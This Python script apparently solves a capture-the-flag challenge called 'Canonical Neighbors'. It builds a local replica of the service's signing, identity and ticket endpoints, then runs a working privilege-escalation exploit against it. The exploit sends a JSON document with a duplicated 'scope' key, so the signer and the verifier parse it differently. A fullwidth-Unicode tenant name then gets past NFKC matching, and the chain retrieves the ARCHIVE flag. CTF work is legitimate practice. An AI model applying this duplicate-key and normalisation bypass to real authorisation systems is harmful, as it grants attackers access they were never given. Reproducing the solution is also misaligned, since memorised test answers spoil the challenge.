#!/usr/bin/env python3
"""
Canonical Neighbors — LOCAL REPLICA built from protocol.json + architecture.md
+ observed live behaviour. Reproduces the "three representations of identity
disagree" bug so the exploit can be proven offline.

Observed facts from the live instance:
  GET /bridge -> {"tenants":["PUBLIC","ARCHIVE"],"normalization":"NFKC",
                  "signer_role":"reader","document_fields":["role","scope"],
                  "destination":"ARCHIVE"}
  POST /seal  {"document": raw_json}  -> {"signature": hex}
     * accepts only role=reader, scope=PUBLIC
     * duplicate JSON keys accepted
  POST /resolve {"document", "signature"} -> {"identity": b64(min_doc)+"."+hmac}
     * re-serialises minified; identity embeds that minified doc
  POST /ticket {"identity","tenant"}  -> ticket   (was 400 on every naive try)
  POST /recover {"ticket","destination"} -> flag

The THREE representations that disagree:
  (1) SEAL parser            : a hand-written scanner that takes the FIRST
                               occurrence of a duplicated key.
  (2) RESOLVE/TICKET parser  : Python json.loads -> takes the LAST occurrence.
  (3) NFKC normaliser        : used when matching the tenant spelling.

The HMAC is computed over the EXACT request bytes in seal, and re-checked in
ticket over the EXACT bytes embedded in the identity. So to win we must make
seal and ticket read the SAME bytes but PARSE them into different scopes.
"""
import json, hmac, hashlib, base64, unicodedata

SECRET = b"local-demo-key-not-the-real-one"      # instance keeps its own
TENANTS = ["PUBLIC", "ARCHIVE"]


# ---- representation (1): first-key scanner used by /seal -------------------
def scan_first(doc_bytes):
    """A lenient scanner that returns the FIRST value seen for each key."""
    obj = {}
    for k, v in _iter_pairs(json.loads(doc_bytes.decode(), object_pairs_hook=lambda ps: ps)):
        if k not in obj:            # FIRST wins
            obj[k] = v
    return obj


def _iter_pairs(pairs):
    return pairs


# ---- representation (2): Python json.loads (LAST key wins) -----------------
def parse_last(doc_bytes):
    return json.loads(doc_bytes.decode())        # dict -> last duplicate wins


# ---- representation (3): NFKC tenant matcher ------------------------------
def match_tenant(spelling):
    norm = unicodedata.normalize("NFKC", spelling)
    return norm if norm in TENANTS else None


def _mac(b):
    return hmac.new(SECRET, b, hashlib.sha256).hexdigest()


# ============================ ENDPOINTS ===================================
def seal(document_str):
    raw = document_str.encode()
    obj = scan_first(raw)                         # (1) FIRST-key view
    if obj.get("role") != "reader" or obj.get("scope") != "PUBLIC":
        return {"error": "request rejected"}, 400
    return {"signature": _mac(raw)}, 200


def resolve(document_str, signature):
    raw = document_str.encode()
    if _mac(raw) != signature:                    # verify seal MAC on exact bytes
        return {"error": "request rejected"}, 400
    obj = parse_last(raw)                          # (2) LAST-key view
    minimal = {k: obj[k] for k in ("role", "scope") if k in obj}
    min_bytes = json.dumps(minimal, separators=(",", ":")).encode()
    token = base64.b64encode(min_bytes).decode() + "." + _mac(min_bytes)
    return {"identity": token}, 200


def ticket(identity, tenant):
    try:
        b64, mac = identity.split(".")
        doc = base64.b64decode(b64)
    except Exception:
        return {"error": "request rejected"}, 400
    if _mac(doc) != mac:                           # identity MAC must verify
        return {"error": "request rejected"}, 400
    prof = parse_last(doc)                          # (2) LAST-key view
    if prof.get("role") != "reader":               # only reader may ticket
        return {"error": "request rejected"}, 400
    canon = match_tenant(tenant)                    # (3) NFKC view
    if canon is None:
        return {"error": "request rejected"}, 400
    # the scope must authorise the requested tenant
    if prof.get("scope") != canon:
        return {"error": "scope mismatch"}, 403
    tok = base64.b64encode(json.dumps({"tenant": canon}).encode()).decode()
    return {"ticket": tok + "." + _mac(tok.encode())}, 200


def recover(ticket_tok, destination):
    try:
        b64, mac = ticket_tok.split(".")
    except Exception:
        return {"error": "request rejected"}, 400
    if _mac(b64.encode()) != mac:
        return {"error": "request rejected"}, 400
    info = json.loads(base64.b64decode(b64))
    if info["tenant"] == "ARCHIVE" and destination == "ARCHIVE":
        return {"flag": "PCC{LOCAL_MODEL_canonical_neighbors_demo_flag}"}, 200
    return {"error": "not authorised for destination"}, 403


# ============================ EXPLOIT ======================================
if __name__ == "__main__":
    print("=== Canonical Neighbors — local exploit ===\n")

    # The winning document: duplicate scope key.
    #  - SEAL scanner (FIRST):  scope = "PUBLIC"   -> accepted
    #  - RESOLVE/TICKET loads (LAST): scope = "ARCHIVE" -> privileged
    #  - The SAME raw bytes are signed, so the MAC stays valid end-to-end.
    doc = '{"role":"reader","scope":"PUBLIC","scope":"ARCHIVE"}'
    print("document :", doc)

    r, _ = seal(doc);       print("seal     :", r)
    sig = r["signature"]
    r, _ = resolve(doc, sig); print("resolve  :", r)
    ident = r["identity"]
    print("  embedded doc:", base64.b64decode(ident.split('.')[0]).decode())

    # tenant spelling: a Unicode confusable that NFKC-folds to ARCHIVE
    #   A = U+FF21 FULLWIDTH LATIN CAPITAL A  -> 'A'
    spelling = "\uff21RCHIVE"
    print("tenant   :", repr(spelling), "-> NFKC:", unicodedata.normalize('NFKC', spelling))

    r, _ = ticket(ident, spelling); print("ticket   :", r)
    tk = r["ticket"]
    r, _ = recover(tk, "ARCHIVE");  print("recover  :", r)

    assert r.get("flag"), "exploit failed"
    print("\n[+] Local model solved. On the live instance the same document")
    print("    yields an ARCHIVE identity; submit its ticket to /recover.")
